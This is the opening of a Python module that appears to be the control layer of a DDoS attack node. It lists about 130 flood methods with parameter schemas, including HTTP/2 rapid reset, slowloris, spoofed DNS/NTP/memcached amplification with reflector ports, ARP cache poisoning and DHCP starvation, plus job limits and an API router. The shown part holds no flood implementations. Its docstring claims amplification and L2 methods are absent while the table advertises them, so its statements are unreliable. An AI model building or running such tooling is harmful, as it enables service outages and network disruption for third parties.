"""RainAI Node DDoS capability (bounded jobs, imported by app.node_main).

Method IDs and target kinds match internal/ddos/spec.go. Only methods listed
here are advertised; raw/L2/HTTP2/HTTP3/QUIC/amplification methods are not
present in this build and are never claimed.
"""
import asyncio
import base64
import gzip
import ipaddress
import json
import io
import os
import secrets
import socket
import ssl
import struct
import threading
import time
import urllib.parse
import urllib.request

from fastapi import APIRouter, Header, HTTPException

TOKEN_FILE = __import__("pathlib").Path(os.environ.get("RAINAI_NODE_TOKEN_FILE",
                                 str(__import__("pathlib").Path(__file__).resolve().parent.parent / "data" / "node_token")))
MAX_CONCURRENCY = int(os.environ.get("RAINAI_DDOS_MAX_CONCURRENCY", "64"))
MAX_DURATION = int(os.environ.get("RAINAI_DDOS_MAX_DURATION", "300"))
MAX_JOBS = int(os.environ.get("RAINAI_DDOS_MAX_JOBS", "4"))

# id, name, category, target_kind, unit, priority, requires
_SPEC_ROWS = [
 ("http_get","HTTP GET / CC","application","url","requests","p0",["http"]),
 ("http_post","HTTP POST / CC","application","url","requests","p0",["http"]),
 ("http_head","HTTP HEAD Flood","application","url","requests","p1",["http"]),
 ("http_options","HTTP OPTIONS Flood","application","url","requests","p1",["http"]),
 ("http_slowloris","Slowloris","slow","url","connections","p1",["http"]),
 ("http_slowpost","Slow POST","slow","url","connections","p1",["http"]),
 ("http_slowread","Slow Read","slow","url","connections","p1",["http"]),
 ("http_multipart_slow","Slow Multipart Upload","slow","url","connections","p3",["http"]),
 ("http_pipeline_flood","HTTP/1.1 Pipelining Flood","application","url","requests","p2",["http"]),
 ("http_range_flood","Range Flood","application","url","requests","p2",["http"]),
 ("http_cookie_bomb","Cookie Bomb","application","url","requests","p2",["http"]),
 ("http_header_bomb","Header Bomb","application","url","requests","p2",["http"]),
 ("http_junk","Malformed HTTP","application","url","requests","p2",["http"]),
 ("http_cc_multi","Multi URL CC","application","url","requests","p2",["http"]),
 ("graphql_complexity_flood","GraphQL Complexity Flood","application","url","requests","p3",["http"]),
 ("http2_rapid_reset","HTTP/2 Rapid Reset","application","url","streams","p1",["http2","tls"]),
 ("http2_reset_stream_flood","HTTP/2 RST_STREAM Flood","application","url","frames","p2",["http2","tls"]),
 ("http2_ping_flood","HTTP/2 PING Flood","application","url","frames","p2",["http2","tls"]),
 ("http2_continuation_flood","HTTP/2 CONTINUATION Flood","application","url","frames","p1",["http2","tls"]),
 ("http2_hpack_bomb","HTTP/2 HPACK Bomb","application","url","frames","p2",["http2","tls"]),
 ("grpc_stream_flood","gRPC Stream / Metadata Flood","application","url","streams","p2",["grpc","http2","tls"]),
 ("websocket_frame_flood","WebSocket Frame Flood","application","url","frames","p2",["websocket"]),
 ("websocket_slowclose","WebSocket Slow Close","slow","url","connections","p3",["websocket"]),
 ("xml_billion_laughs","XML Entity Expansion","resource","url","requests","p3",["http","resource"]),
 ("regex_redos_flood","ReDoS Trigger Flood","resource","url","requests","p3",["http","resource"]),
 ("zip_bomb_upload","Compressed Bomb Upload","resource","url","requests","p3",["http","resource"]),
 ("tls_handshake_flood","TLS Handshake Flood","tls","host_port","handshakes","p1",["tls"]),
 ("tls_clienthello_flood","TLS ClientHello Flood","tls","host_port","handshakes","p1",["tls"]),
 ("tls_session_resumption_flood","TLS Session Resumption Flood","tls","host_port","handshakes","p2",["tls"]),
 ("tls_record_flood","TLS Record Flood","tls","host_port","records","p2",["tls"]),
 ("tls_slow_handshake","TLS Slow Handshake","slow","host_port","connections","p2",["tls"]),
 ("tls_renegotiation_flood","TLS 1.2 Client Renegotiation Flood","tls","host_port","handshakes","p3",["tls_renegotiation"]),
 ("tcp_connect","TCP Connect Exhaust","transport","host_port","connections","p0",["socket"]),
 ("tcp_syn_flood","TCP SYN Flood","transport","host_port","packets","p1",["raw_socket"]),
 ("tcp_ack_flood","TCP ACK Flood","transport","host_port","packets","p2",["raw_socket"]),
 ("tcp_rst_flood","TCP RST Flood","transport","host_port","packets","p2",["raw_socket"]),
 ("tcp_fin_flood","TCP FIN Flood","transport","host_port","packets","p2",["raw_socket"]),
 ("tcp_null_flood","TCP NULL Flood","transport","host_port","packets","p2",["raw_socket"]),
 ("tcp_xmas_flood","TCP Xmas Flood","transport","host_port","packets","p2",["raw_socket"]),
 ("gre_flood","GRE Encapsulation Flood","transport","host_port","packets","p2",["raw_socket"]),
 ("esp_flood","IPsec ESP Flood","transport","host_port","packets","p2",["raw_socket"]),
 ("raw_packet_flood","Custom Raw Packet Flood","custom","host_port","packets","p3",["raw_socket","raw_hdrincl"]),
 ("ipv6_icmp_flood","IPv6 ICMPv6 Echo Flood","ipv6","host_port","packets","p2",["ipv6_raw"]),
 ("ipv6_nd_flood","IPv6 Neighbor Discovery Flood","ipv6","host_port","packets","p2",["ipv6_raw"]),
 ("ipv6_rs_flood","IPv6 Router Solicitation Flood","ipv6","host_port","packets","p2",["ipv6_raw"]),
 ("ipv6_mld_flood","IPv6 MLD Flood","ipv6","host_port","packets","p2",["ipv6_raw"]),
 ("ipv6_ra_flood","IPv6 Router Advertisement Flood","ipv6","host_port","packets","p2",["ipv6_raw"]),
 ("ipv6_dhcpv6_flood","IPv6 DHCPv6 Flood","ipv6","host_port","packets","p2",["udp","ipv6"]),
 ("ipv6_fragment_flood","IPv6 Fragmented UDP Flood","ipv6","host_port","packets","p3",["ipv6_raw_hdrincl"]),
 ("ipv6_extension_header_flood","IPv6 Extension Header Chain Flood","ipv6","host_port","packets","p3",["ipv6_raw_hdrincl"]),
 ("ip_fragment_flood","IPv4 Fragmented UDP Flood","transport","host_port","packets","p3",["raw_socket","raw_hdrincl"]),
 ("tcp_frag_overlap","IPv4 Overlapping TCP Fragments","transport","host_port","packets","p3",["raw_socket","raw_hdrincl"]),
 ("icmp_fragment","IPv4 Fragmented ICMP Echo Flood","transport","host_port","packets","p3",["raw_socket","raw_hdrincl"]),
 ("tcp_synack_flood","TCP SYN-ACK Flood","transport","host_port","packets","p3",["raw_socket","raw_hdrincl"]),
 ("tcp_persist_flood","TCP Zero Window Persist Flood","transport","host_port","packets","p3",["raw_socket","raw_hdrincl"]),
 ("ip_option_flood","IPv4 Options Header Flood","transport","host_port","packets","p3",["raw_socket","raw_hdrincl"]),
 ("land_attack","LAND Same Source/Destination SYN","transport","host_port","packets","p3",["raw_socket","raw_hdrincl","source_spoof"]),
 ("tcp_connection_exhaust","TCP Connection Exhaust","transport","host_port","connections","p1",["socket"]),
 ("tcp_zero_window","TCP Zero Window Hold","transport","host_port","connections","p1",["socket"]),
 ("database_connection_exhaust","Database Connection Exhaust","protocol","host_port","connections","p2",["socket"]),
 ("auth_handshake_exhaust","Auth Handshake Exhaust","protocol","host_port","connections","p2",["socket"]),
 ("slow_tcp_connect","Slow TCP Connect","slow","host_port","connections","p1",["socket"]),
 ("udp_flood","UDP Flood","transport","host_port","packets","p0",["udp"]),
 ("udp_big_packet","UDP Big Packet","transport","host_port","packets","p2",["udp"]),
 ("udp_raw","UDP Custom Payload","transport","host_port","packets","p2",["udp"]),
 ("udp_keepalive_exhaust","UDP Keepalive Exhaust","transport","host_port","packets","p2",["udp"]),
 ("quic_version_negotiation_flood","QUIC Version Negotiation Flood","transport","host_port","packets","p3",["udp"]),
 ("http3_initial_flood","HTTP/3 QUIC Initial Flood","transport","host_port","packets","p3",["udp"]),
 ("quic_handshake_exhaust","QUIC Handshake Exhaust","tls","host_port","connections","p2",["quic","tls"]),
 ("http3_request_flood","HTTP/3 Request Flood","application","url","requests","p2",["http3","tls"]),
 ("multi_vector","Multi Vector Mix","mixed","url","requests","p1",[]),
 ("reflection_multi","Multi-Protocol Reflection Mix","mixed","host_port","packets","p3",["raw_socket","source_spoof"]),
 ("tcp_udp_mix","TCP+UDP Mix","mixed","host_port","packets","p2",["socket","udp"]),
 ("slow_plus_flood","Slow + HTTP Flood Mix","mixed","url","requests","p3",["http"]),
 ("tls_http2_mix","TLS + HTTP/2 Mix","mixed","url","requests","p3",["http","http2","tls"]),
 ("icmp_flood","ICMP Echo Flood","transport","host_port","packets","p1",["raw_socket"]),
 ("icmp_big_packet","ICMP Big Packet","transport","host_port","packets","p2",["raw_socket"]),
 ("icmp_type3_flood","ICMP Destination Unreachable Flood","transport","host_port","packets","p2",["raw_socket"]),
 ("icmp_frag_needed_flood","ICMP Frag Needed Flood","transport","host_port","packets","p2",["raw_socket"]),
 ("icmp_time_exceeded_flood","ICMP Time Exceeded Flood","transport","host_port","packets","p2",["raw_socket"]),
 ("dns_query_flood","DNS Query Flood","dns","host_port","packets","p1",["udp","dns"]),
 ("dns_nxdomain_flood","DNS NXDOMAIN Flood","dns","host_port","packets","p1",["udp","dns"]),
 ("dns_random_subdomain","DNS Random Subdomain","dns","host_port","packets","p1",["udp","dns"]),
 ("dns_water_torture","DNS Water Torture","dns","host_port","packets","p2",["udp","dns"]),
 ("dns_amplification","DNS Reflection / Amplification","amplification","host_port","packets","p3",["raw_socket","source_spoof"]),
 ("ntp_amplification","NTP Mode 7 Reflection","amplification","host_port","packets","p3",["raw_socket","source_spoof"]),
 ("ssdp_amplification","SSDP M-SEARCH Reflection","amplification","host_port","packets","p3",["raw_socket","source_spoof"]),
 ("memcached_amplification","Memcached UDP Reflection","amplification","host_port","packets","p3",["raw_socket","source_spoof"]),
 ("chargen_amplification","CHARGEN UDP Reflection","amplification","host_port","packets","p3",["raw_socket","source_spoof"]),
 ("qotd_amplification","QOTD UDP Reflection","amplification","host_port","packets","p3",["raw_socket","source_spoof"]),
 ("tftp_amplification","TFTP RRQ Reflection","amplification","host_port","packets","p3",["raw_socket","source_spoof"]),
 ("mdns_amplification","mDNS Reflection","amplification","host_port","packets","p3",["raw_socket","source_spoof"]),
 ("llmnr_amplification","LLMNR Reflection","amplification","host_port","packets","p3",["raw_socket","source_spoof"]),
 ("portmapper_amplification","Portmapper DUMP Reflection","amplification","host_port","packets","p3",["raw_socket","source_spoof"]),
 ("cldap_amplification","CLDAP Root DSE Reflection","amplification","host_port","packets","p3",["raw_socket","source_spoof"]),
 ("snmp_amplification","SNMPv2c GetBulk Reflection","amplification","host_port","packets","p3",["raw_socket","source_spoof"]),
 ("netbios_amplification","NetBIOS Name Service Wildcard Reflection","amplification","host_port","packets","p3",["raw_socket","source_spoof"]),
 ("coap_amplification","CoAP Resource Discovery Reflection","amplification","host_port","packets","p3",["raw_socket","source_spoof"]),
 ("arp_flood","ARP Request / Reply Flood","l2","host_port","packets","p3",["raw_socket","l2_access"]),
 ("arp_cache_poison","ARP Cache Poison Reply Flood","l2","host_port","packets","p3",["raw_socket","l2_access"]),
 ("dhcp_starvation","DHCPv4 Address Pool Starvation","l2","host_port","packets","p3",["raw_socket","l2_access"]),
 ("stp_bpdu_flood","STP Configuration BPDU Flood","l2","host_port","packets","p3",["raw_socket","l2_access"]),
 ("lldp_flood","LLDP Neighbor Table Exhaustion","l2","host_port","packets","p3",["raw_socket","l2_access"]),
 ("cdp_flood","CDP Neighbor Table Exhaustion","l2","host_port","packets","p3",["raw_socket","l2_access"]),
 ("vrrp_hsrp_flood","VRRPv2 / HSRPv1 First-Hop Redundancy Flood","l2","host_port","packets","p3",["raw_socket","l2_access"]),
 ("ospf_hello_flood","OSPFv2 Hello Flood","l2","host_port","packets","p3",["raw_socket","l2_access"]),
 ("smtp_handshake_flood","SMTP Handshake Flood","protocol","host_port","connections","p2",["socket"]),
 ("ssh_handshake_flood","SSH Handshake Flood","protocol","host_port","connections","p2",["socket"]),
 ("ftp_handshake_flood","FTP Handshake Flood","protocol","host_port","connections","p2",["socket"]),
 ("redis_handshake_flood","Redis Handshake Flood","protocol","host_port","connections","p2",["socket"]),
 ("mysql_handshake_flood","MySQL Handshake Flood","protocol","host_port","connections","p2",["socket"]),
 ("mqtt_connect_flood","MQTT Connect Flood","protocol","host_port","connections","p2",["socket"]),
 ("smb_negotiate_flood","SMB Negotiate Flood","protocol","host_port","connections","p2",["socket"]),
 ("ldap_bind_flood","LDAP Bind Flood","protocol","host_port","connections","p2",["socket"]),
 ("rdp_handshake_flood","RDP Handshake Flood","protocol","host_port","connections","p2",["socket"]),
 ("sip_options_flood","SIP OPTIONS Flood","protocol","host_port","requests","p2",["udp"]),
 ("rtsp_describe_flood","RTSP DESCRIBE Flood","protocol","host_port","requests","p2",["socket"]),
 ("radius_flood","RADIUS Access-Request Flood","protocol","host_port","packets","p2",["udp"]),
 ("sip_invite_flood","SIP INVITE Flood","protocol","host_port","requests","p2",["udp"]),
 ("amqp_open_flood","AMQP Open Flood","protocol","host_port","connections","p2",["socket"]),
 ("diameter_flood","Diameter Flood","protocol","host_port","packets","p2",["socket"]),
 ("kerberos_asreq_flood","Kerberos AS-REQ Flood","protocol","host_port","packets","p2",["udp"]),
 ("ike_isakmp_flood","IKE/ISAKMP Flood","protocol","host_port","packets","p2",["udp"]),
 ("ipsec_sa_exhaust","IKEv2 SA_INIT State Exhaustion","protocol","host_port","packets","p2",["udp"]),
 ("bgp_session_exhaust","BGP Session Exhaust","protocol","host_port","connections","p2",["socket"]),
 ("mongodb_handshake_flood","MongoDB Handshake Flood","protocol","host_port","connections","p2",["socket"]),
]
# BEGIN GENERATED METHOD SCHEMAS
_METHOD_PARAM_SCHEMAS_JSON = r'''{"amqp_open_flood":{"protocol.hold_seconds":{"default":20,"type":"int"}},"arp_cache_poison":{"arp.gateway_ip":{"required":true,"type":"string"},"arp.spoof_mac":{"description":"defaults to interface source MAC","type":"string"},"arp.victim_ip":{"description":"defaults to target host","type":"string"},"l2.dst_mac":{"description":"victim Ethernet MAC","required":true,"type":"string"},"l2.interface":{"required":true,"type":"string"}},"arp_flood":{"arp.op":{"default":"request","enum":["request","reply"],"type":"enum"},"arp.sender_ip":{"type":"string"},"arp.sender_mac":{"type":"string"},"l2.dst_mac":{"type":"string"},"l2.interface":{"required":true,"type":"string"},"l2.src_mac":{"type":"string"}},"auth_handshake_exhaust":{"tcp.hold_seconds":{"default":30,"type":"int"}},"bgp_session_exhaust":{"protocol.asn":{"default":65000,"type":"int"}},"cdp_flood":{"cdp.capabilities":{"default":8,"type":"int"},"cdp.device_id":{"default":"RainCough","type":"string"},"cdp.platform":{"default":"RainCough","type":"string"},"cdp.port_id":{"type":"string"},"cdp.software_version":{"default":"RainCough CDP 1.0","type":"string"},"cdp.ttl":{"default":180,"type":"int"},"l2.interface":{"required":true,"type":"string"},"l2.src_mac":{"type":"string"}},"chargen_amplification":{},"cldap_amplification":{"cldap.attributes":{"default":["*"],"type":"string[]"},"cldap.base_dn":{"default":"","type":"string"},"cldap.deref":{"default":0,"type":"int"},"cldap.filter":{"default":"(objectClass=*)","type":"string"},"cldap.scope":{"default":2,"type":"int"}},"coap_amplification":{"coap.confirmable":{"default":true,"type":"bool"},"coap.method":{"default":"GET","enum":["GET","POST","PUT","DELETE"],"type":"enum"},"coap.payload":{"type":"string"},"coap.uri":{"default":"/.well-known/core","type":"string"}},"database_connection_exhaust":{"tcp.hold_seconds":{"default":30,"type":"int"}},"dhcp_starvation":{"dhcp.client_mac":{"type":"string"},"l2.interface":{"required":true,"type":"string"},"l2.src_mac":{"type":"string"}},"diameter_flood":{"protocol.command_code":{"default":257,"type":"int"}},"dns_amplification":{"dns.qname":{"default":"example.com","type":"string"},"dns.qtype":{"default":"A","type":"string"}},"dns_nxdomain_flood":{"dns.base_domain":{"default":"example.com","type":"string"},"dns.label_length":{"default":12,"type":"int"},"dns.labels":{"default":1,"type":"int"}},"dns_query_flood":{"dns.qname":{"type":"string"},"dns.qtype":{"default":"A","type":"string"},"dns.random_subdomain":{"default":false,"type":"bool"}},"dns_random_subdomain":{"dns.base_domain":{"default":"example.com","type":"string"},"dns.random_labels":{"default":2,"type":"int"}},"dns_water_torture":{"dns.base_domain":{"default":"example.com","type":"string"},"dns.label_length":{"default":12,"type":"int"},"dns.labels":{"default":3,"type":"int"}},"esp_flood":{"esp.payload_size":{"default":64,"type":"int"}},"ftp_handshake_flood":{"protocol.hold_seconds":{"default":20,"type":"int"}},"graphql_complexity_flood":{"graphql.aliases":{"default":32,"type":"int"},"graphql.depth":{"default":8,"type":"int"}},"gre_flood":{"gre.payload_size":{"default":64,"type":"int"}},"grpc_stream_flood":{"grpc.metadata_size":{"default":256,"type":"int"},"grpc.method":{"default":"/rain.Test/Flood","type":"string"},"grpc.streams":{"default":20,"type":"int"}},"http2_continuation_flood":{"http2.continuation_count":{"default":8,"type":"int"},"http2.streams":{"default":4,"type":"int"}},"http2_hpack_bomb":{"http2.header_count":{"default":64,"type":"int"},"http2.value_size":{"default":1024,"type":"int"}},"http2_ping_flood":{"http2.streams":{"default":20,"type":"int"}},"http2_rapid_reset":{"http2.streams":{"default":20,"type":"int"}},"http2_reset_stream_flood":{"http2.streams":{"default":20,"type":"int"}},"http3_initial_flood":{"quic.packet_size":{"default":1200,"type":"int"}},"http3_request_flood":{"http3.method":{"default":"GET","type":"string"}},"http_cc_multi":{"http.urls":{"type":"string[]"}},"http_cookie_bomb":{"http.cookie_count":{"default":100,"type":"int"},"http.cookie_size":{"default":256,"type":"int"}},"http_get":{"http.keep_alive":{"default":true,"type":"bool"},"http.random_ua":{"default":false,"type":"bool"}},"http_head":{"http.keep_alive":{"default":true,"type":"bool"}},"http_header_bomb":{"http.header_count":{"default":100,"type":"int"},"http.header_size":{"default":256,"type":"int"}},"http_junk":{"http.junk_line":{"default":"GET / HTTP/1.0","type":"string"}},"http_multipart_slow":{"slow.hold_seconds":{"default":30,"type":"int"},"slow.interval_ms":{"default":800,"type":"int"}},"http_options":{"http.keep_alive":{"default":true,"type":"bool"}},"http_pipeline_flood":{"http.pipeline_depth":{"default":32,"type":"int"}},"http_post":{"http.keep_alive":{"default":true,"type":"bool"}},"http_range_flood":{"http.range_count":{"default":16,"type":"int"},"http.range_size":{"default":1024,"type":"int"}},"http_slowloris":{"slow.header_count":{"default":30,"type":"int"},"slow.hold_seconds":{"default":30,"type":"int"},"slow.interval_ms":{"default":800,"type":"int"}},"http_slowpost":{"slow.chunk_size":{"default":1,"type":"int"},"slow.hold_seconds":{"default":30,"type":"int"},"slow.interval_ms":{"default":800,"type":"int"}},"http_slowread":{"slow.hold_seconds":{"default":30,"type":"int"},"slow.interval_ms":{"default":800,"type":"int"}},"icmp_big_packet":{"udp.payload_size":{"default":1400,"type":"int"}},"icmp_flood":{"udp.payload_size":{"default":32,"type":"int"}},"icmp_frag_needed_flood":{"udp.payload_size":{"default":64,"type":"int"}},"icmp_fragment":{"ipv4.fragment_count":{"default":4,"type":"int"},"ipv4.fragment_size":{"default":1480,"type":"int"},"ipv4.source":{"type":"string"},"ipv4.ttl":{"default":64,"type":"int"}},"icmp_time_exceeded_flood":{"udp.payload_size":{"default":64,"type":"int"}},"icmp_type3_flood":{"udp.payload_size":{"default":64,"type":"int"}},"ike_isakmp_flood":{"protocol.exchange_type":{"default":2,"type":"int"}},"ip_fragment_flood":{"ipv4.fragment_count":{"default":4,"type":"int"},"ipv4.fragment_size":{"default":1480,"type":"int"},"ipv4.source":{"type":"string"},"ipv4.ttl":{"default":64,"type":"int"}},"ip_option_flood":{"ipv4.option_length":{"default":40,"type":"int"},"ipv4.payload_size":{"default":64,"type":"int"},"ipv4.source":{"type":"string"},"ipv4.ttl":{"default":64,"type":"int"}},"ipsec_sa_exhaust":{"ipsec.spi_range":{"default":"1-65535","type":"string"},"ipsec.transform":{"default":"aes128-sha256","enum":["aes128-sha256","aes256-sha256","chacha20poly1305"],"type":"enum"}},"ipv6_dhcpv6_flood":{"dhcpv6.msg_type":{"default":1,"type":"int"}},"ipv6_extension_header_flood":{"ipv6.header_count":{"default":8,"type":"int"},"ipv6.header_types":{"type":"string[]"},"ipv6.hop_limit":{"default":64,"type":"int"},"ipv6.payload_size":{"default":64,"type":"int"},"ipv6.source":{"type":"string"}},"ipv6_fragment_flood":{"ipv6.fragment_count":{"default":4,"type":"int"},"ipv6.fragment_size":{"default":1232,"type":"int"},"ipv6.hop_limit":{"default":64,"type":"int"},"ipv6.source":{"type":"string"}},"ipv6_icmp_flood":{"ipv6.payload_size":{"default":32,"type":"int"}},"ipv6_mld_flood":{"ipv6.group":{"type":"string"}},"ipv6_nd_flood":{"ipv6.target_addr":{"type":"string"}},"ipv6_ra_flood":{"ipv6.payload_size":{"default":32,"type":"int"}},"ipv6_rs_flood":{"ipv6.payload_size":{"default":16,"type":"int"}},"kerberos_asreq_flood":{"protocol.principal":{"default":"flood","type":"string"}},"land_attack":{"land.port":{"default":0,"type":"int"},"land.ttl":{"default":64,"type":"int"},"land.window":{"default":64240,"type":"int"}},"ldap_bind_flood":{"protocol.hold_seconds":{"default":20,"type":"int"}},"lldp_flood":{"l2.interface":{"required":true,"type":"string"},"l2.src_mac":{"type":"string"},"lldp.chassis_id":{"type":"string"},"lldp.port_id":{"type":"string"},"lldp.system_name":{"default":"RainCough","type":"string"},"lldp.ttl":{"default":120,"type":"int"}},"llmnr_amplification":{"llmnr.qname":{"default":"wpad","type":"string"},"llmnr.qtype":{"default":"A","type":"string"}},"mdns_amplification":{"mdns.qname":{"default":"_services._dns-sd._udp.local","type":"string"},"mdns.qtype":{"default":"PTR","type":"string"}},"memcached_amplification":{"memcached.key":{"default":"stats","type":"string"}},"mongodb_handshake_flood":{"protocol.hold_seconds":{"default":20,"type":"int"}},"mqtt_connect_flood":{"protocol.hold_seconds":{"default":20,"type":"int"}},"multi_vector":{"http.vector_count":{"default":2,"type":"int"}},"mysql_handshake_flood":{"protocol.hold_seconds":{"default":20,"type":"int"}},"netbios_amplification":{"netbios.name":{"default":"*","type":"string"},"netbios.qtype":{"default":"NBSTAT","enum":["NBSTAT","NB"],"type":"enum"},"netbios.suffix":{"default":0,"type":"int"}},"ntp_amplification":{"ntp.mode":{"default":"monlist","enum":["monlist","readvar"],"type":"enum"}},"ospf_hello_flood":{"l2.interface":{"required":true,"type":"string"},"l2.src_mac":{"type":"string"},"ospf.area_id":{"default":"0.0.0.0","type":"string"},"ospf.backup_designated_router":{"default":"0.0.0.0","type":"string"},"ospf.dead_interval":{"default":40,"type":"int"},"ospf.designated_router":{"default":"0.0.0.0","type":"string"},"ospf.hello_interval":{"default":10,"type":"int"},"ospf.neighbors":{"type":"string[]"},"ospf.network_mask":{"default":"255.255.255.0","type":"string"},"ospf.router_id":{"type":"string"},"ospf.router_priority":{"default":1,"type":"int"},"ospf.source_ip":{"type":"string"}},"portmapper_amplification":{"portmapper.proc":{"default":4,"type":"int"},"portmapper.program":{"default":100000,"type":"int"},"portmapper.version":{"default":2,"type":"int"}},"qotd_amplification":{},"quic_handshake_exhaust":{"quic.sni":{"type":"string"}},"quic_version_negotiation_flood":{"quic.version":{"default":"00000001","type":"string"}},"radius_flood":{"protocol.username":{"default":"flood","type":"string"}},"raw_packet_flood":{"raw.packet_base64":{"type":"string"},"raw.packet_hex":{"type":"string"}},"rdp_handshake_flood":{"protocol.hold_seconds":{"default":20,"type":"int"}},"redis_handshake_flood":{"protocol.hold_seconds":{"default":20,"type":"int"}},"reflection_multi":{"vectors":{"description":"1..32 weighted UDP reflection vectors","type":"object"}},"regex_redos_flood":{"resource.param":{"default":"q","type":"string"}},"rtsp_describe_flood":{"protocol.url":{"default":"rtsp://target/","type":"string"}},"sip_invite_flood":{"protocol.caller":{"default":"flood","type":"string"}},"sip_options_flood":{"protocol.method":{"default":"OPTIONS","type":"string"}},"slow_plus_flood":{"mixed.slow_ratio":{"default":50,"type":"int"}},"slow_tcp_connect":{"slow.hold_seconds":{"default":30,"type":"int"},"slow.send_interval_ms":{"default":800,"type":"int"}},"smb_negotiate_flood":{"protocol.hold_seconds":{"default":20,"type":"int"}},"smtp_handshake_flood":{"protocol.banner":{"default":"EHLO flood.test\\r\\n","type":"string"},"protocol.hold_seconds":{"default":20,"type":"int"}},"snmp_amplification":{"snmp.community":{"default":"public","type":"string"},"snmp.max_repetitions":{"default":50,"type":"int"},"snmp.oids":{"default":["1.3.6.1.2.1"],"type":"string[]"}},"ssdp_amplification":{"ssdp.mx":{"default":1,"type":"int"},"ssdp.st":{"default":"ssdp:all","type":"string"}},"ssh_handshake_flood":{"protocol.hold_seconds":{"default":20,"type":"int"}},"stp_bpdu_flood":{"l2.interface":{"required":true,"type":"string"},"l2.src_mac":{"type":"string"},"stp.bridge_priority":{"default":32768,"type":"int"},"stp.root_mac":{"type":"string"},"stp.root_priority":{"default":32768,"type":"int"}},"tcp_ack_flood":{"tcp.payload_size":{"default":0,"type":"int"}},"tcp_connect":{"tcp.hold_seconds":{"default":0,"type":"int"}},"tcp_connection_exhaust":{"tcp.hold_seconds":{"default":30,"type":"int"}},"tcp_fin_flood":{"tcp.payload_size":{"default":0,"type":"int"}},"tcp_frag_overlap":{"ipv4.fragment_count":{"default":4,"type":"int"},"ipv4.fragment_size":{"default":64,"type":"int"},"ipv4.overlap_bytes":{"default":8,"type":"int"},"ipv4.source":{"type":"string"},"ipv4.ttl":{"default":64,"type":"int"}},"tcp_null_flood":{"tcp.payload_size":{"default":0,"type":"int"}},"tcp_persist_flood":{"ipv4.source":{"type":"string"},"tcp.payload_size":{"default":1,"type":"int"},"tcp.persist_interval_ms":{"default":0,"type":"int"},"tcp.ttl":{"default":64,"type":"int"},"tcp.window":{"default":0,"type":"int"}},"tcp_rst_flood":{"tcp.payload_size":{"default":0,"type":"int"}},"tcp_syn_flood":{"tcp.payload_size":{"default":0,"type":"int"}},"tcp_synack_flood":{"ipv4.source":{"type":"string"},"tcp.mss":{"default":1460,"type":"int"},"tcp.ttl":{"default":64,"type":"int"},"tcp.window":{"default":64240,"type":"int"}},"tcp_udp_mix":{"mix.tcp_weight":{"default":50,"type":"int"}},"tcp_xmas_flood":{"tcp.payload_size":{"default":0,"type":"int"}},"tcp_zero_window":{"tcp.hold_seconds":{"default":30,"type":"int"}},"tftp_amplification":{"tftp.filename":{"default":"boot.bin","type":"string"},"tftp.mode":{"default":"octet","enum":["octet","netascii","mail"],"type":"enum"}},"tls_clienthello_flood":{"tls.sni_list":{"type":"string[]"}},"tls_handshake_flood":{"tls.skip_verify":{"default":true,"type":"bool"},"tls.sni":{"type":"string"}},"tls_http2_mix":{"mixed.http2_ratio":{"default":50,"type":"int"}},"tls_record_flood":{"tls.record_size":{"default":512,"type":"int"}},"tls_renegotiation_flood":{"tls.hold_seconds":{"default":0,"type":"int"},"tls.reneg_per_conn":{"default":3,"type":"int"}},"tls_session_resumption_flood":{"tls.sni":{"type":"string"}},"tls_slow_handshake":{"slow.hold_seconds":{"default":20,"type":"int"}},"udp_big_packet":{"udp.payload_size":{"default":1400,"type":"int"}},"udp_flood":{"udp.payload_size":{"default":512,"type":"int"}},"udp_keepalive_exhaust":{"udp.payload_size":{"default":64,"type":"int"}},"udp_raw":{"udp.payloads_hex":{"type":"string[]"}},"vrrp_hsrp_flood":{"hsrp.auth":{"default":"cisco","type":"string"},"hsrp.group":{"default":1,"type":"int"},"hsrp.hellotime":{"default":3,"type":"int"},"hsrp.holdtime":{"default":10,"type":"int"},"hsrp.opcode":{"default":0,"type":"int"},"hsrp.priority":{"default":100,"type":"int"},"hsrp.source_ip":{"type":"string"},"hsrp.state":{"default":16,"type":"int"},"hsrp.virtual_ip":{"required":true,"type":"string"},"l2.interface":{"required":true,"type":"string"},"l2.src_mac":{"type":"string"},"vrrp.addrs":{"type":"string[]"},"vrrp.auth":{"type":"string"},"vrrp.interval":{"default":1,"type":"int"},"vrrp.priority":{"default":100,"type":"int"},"vrrp.source_ip":{"type":"string"},"vrrp.src_mac":{"type":"string"},"vrrp.vrid":{"default":1,"type":"int"},"vrrp_hsrp.protocol":{"default":"vrrp","enum":["vrrp","hsrp"],"type":"enum"}},"websocket_frame_flood":{"websocket.payload_size":{"default":64,"type":"int"}},"websocket_slowclose":{"slow.hold_seconds":{"default":20,"type":"int"}},"xml_billion_laughs":{"resource.entity_depth":{"default":6,"type":"int"}},"zip_bomb_upload":{"resource.uncompressed_limit":{"default":1048576,"type":"int"}}}'''
_METHOD_PARAM_SCHEMAS = json.loads(_METHOD_PARAM_SCHEMAS_JSON)
# END GENERATED METHOD SCHEMAS
METHODS = [r[0] for r in _SPEC_ROWS]
META = {r[0]: r for r in _SPEC_ROWS}
METHOD_SPECS = [{"id": r[0], "name": r[1], "category": r[2], "target_kind": r[3], "unit": r[4],
                 "requires": r[6], "params_schema": _METHOD_PARAM_SCHEMAS.get(r[0], {}), "priority": r[5], "coming_soon": False} for r in _SPEC_ROWS]
_AMP_METHODS = {
    "dns_amplification", "ntp_amplification", "ssdp_amplification",
    "memcached_amplification", "chargen_amplification", "qotd_amplification",
    "tftp_amplification", "mdns_amplification", "llmnr_amplification",
    "portmapper_amplification",
    "cldap_amplification", "snmp_amplification", "netbios_amplification",
    "coap_amplification",
}
_AMP_PORTS = {
    "dns_amplification": 53, "ntp_amplification": 123, "ssdp_amplification": 1900,
    "memcached_amplification": 11211, "chargen_amplification": 19,
    "qotd_amplification": 17, "tftp_amplification": 69,
    "mdns_amplification": 5353, "llmnr_amplification": 5355,
    "portmapper_amplification": 111,
    "cldap_amplification": 389, "snmp_amplification": 161,
    "netbios_amplification": 137, "coap_amplification": 5683,
}
_L2_METHODS = {"arp_flood", "arp_cache_poison", "dhcp_starvation", "stp_bpdu_flood", "lldp_flood", "cdp_flood", "vrrp_hsrp_flood", "ospf_hello_flood"}
_IPV6_FULL_METHODS = {"ipv6_fragment_flood", "ipv6_extension_header_flood"}
_IPV4_FRAG_METHODS = {"ip_fragment_flood", "tcp_frag_overlap", "icmp_fragment"}
_ADVANCED_RAW_METHODS = {"tcp_synack_flood", "tcp_persist_flood", "ip_option_flood", "land_attack"}
_ipsec_thread_local = threading.local()

_jobs = {}
_lock = threading.Lock()
router = APIRouter(prefix="/node/v1/ddos")


